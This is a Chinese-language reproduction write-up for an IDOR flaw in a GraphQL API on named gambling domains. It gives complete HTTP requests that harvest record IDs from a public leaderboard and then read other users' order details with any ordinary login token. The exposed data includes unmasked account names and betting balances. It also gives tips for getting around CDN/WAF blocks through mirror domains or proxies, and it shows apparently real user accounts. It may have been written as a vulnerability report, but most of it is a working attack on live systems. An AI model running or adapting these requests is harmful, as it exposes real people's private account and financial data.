# HighlightBoardLotteryOrderDetail 横向 IDOR（复现文档）

## 前置
- 任意一个已注册普通用户账号的 `authorization` token（放裸 token，不加 `Bearer`）。
- `record_id` 来自匿名可读的 HighlightBoard 榜单，不需要凭据。
- 主域被 403 时用镜像域（token 跨域通用），或经录制代理出口。

## 1) 匿名枚举源：拿他人 record_id + 掩码账号
```http
POST /APIV2/GraphQL HTTP/1.1
Host: 888.dsyule58.com
Content-Type: application/json

{"query":"{ HighlightBoard(input:{board_type:Enum1}) { rows { record_id user_account bet_amount win_amount bet_at } } }"}
```
```json
HTTP/1.1 200
{"data":{"HighlightBoard":{"rows":[
  {"record_id":"NGSOFORIL","user_account":"xi****66","bet_amount":"1,120",...},
  {"record_id":"OQMIPIKUM","user_account":"ji****88",...}
]}}}
```
Enum1/Enum2 两个榜各约 25 条，持续刷新，可循环采集。

## 2) 阴性基线：匿名调用被拦
同上 query 改为
```json
{"query":"{ HighlightBoardLotteryOrderDetail(input:{record_id:\"NGSOFORIL\"}) { order_id user_account bet_balance result_balance bet_info } }"}
```
不带 authorization →
```json
HTTP/1.1 200
{"errors":[{"message":"用户尚未登入","error_code":10004}],"data":{"HighlightBoardLotteryOrderDetail":null}}
```
说明接口要求登录，但只到"登录"这一层。

## 3) 主验证：普通 token 读他人注单
```http
POST /APIV2/GraphQL HTTP/1.1
Host: 888.dsyule58.com
Content-Type: application/json
Authorization: <任意普通用户裸 token>

{"query":"{ HighlightBoardLotteryOrderDetail(input:{record_id:\"NGSOFORIL\"}) { order_id user_account bet_balance result_balance bet_info order_result game_type_name create_time } }"}
```
```json
HTTP/1.1 200
{"data":{"HighlightBoardLotteryOrderDetail":{
  "order_id":"NGSOFORIL","user_account":"xiaotian8866",
  "bet_balance":"1,120","result_balance":"658.019","bet_info":"..."}}}
```
榜单同 id 显示 `xi****66`，返回全名 `xiaotian8866`，掩码前后缀吻合。

## 4) 归属校验缺失的证明
换另一个无关受控账号的 token 请求同一 record_id，同样成功 → 不是某个账号的特权，接口完全没有 owner 校验。

## 5) 伪阳性排除
- 不存在的 id：`ZZZZNOTEXIST9`、改动一位、全小写 → `error_code 10002` + `data:null`。
- 因此返回数据即为真实记录，不是兜底回显。

## 6) 镜像域
```http
POST /APIV2/GraphQL HTTP/1.1
Host: 666.dsyule1170.com
Authorization: <同一 token>
{"query":"{ HighlightBoardLotteryOrderDetail(input:{record_id:\"QEPVKLLIO\"}) { order_id user_account bet_balance result_balance } }"}
```
→ `user_account: guaji9168`（榜单掩码 `gu****68`）。抽样镜像 24/24 命中，主域 8/8 命中。

## 判据
- 匿名 → 10004「用户尚未登入」。
- 登录 + 有效 record_id → 200 且 `user_account` 为未脱敏全名，余额/下注字段与榜单掩码吻合。
- record_id 无效 → 10002，`data:null`。
- 两个互不相关的账号对同一 record_id 都能读 → 无归属校验。

## 失败常见原因
- 主域 403：出口 IP 被 CDN/WAF 封，换镜像域 `666.dsyule1170.com` / `666.dsyule2320.com` 或录制代理。
- authorization 加了 `Bearer ` → 被当匿名，回 10004。
- record_id 盲猜无效（9 位字母），必须先从匿名榜单采集。
- 用 `User.lottery_order_detail(id)` 变体 → 10002，别在这条路上耗时间。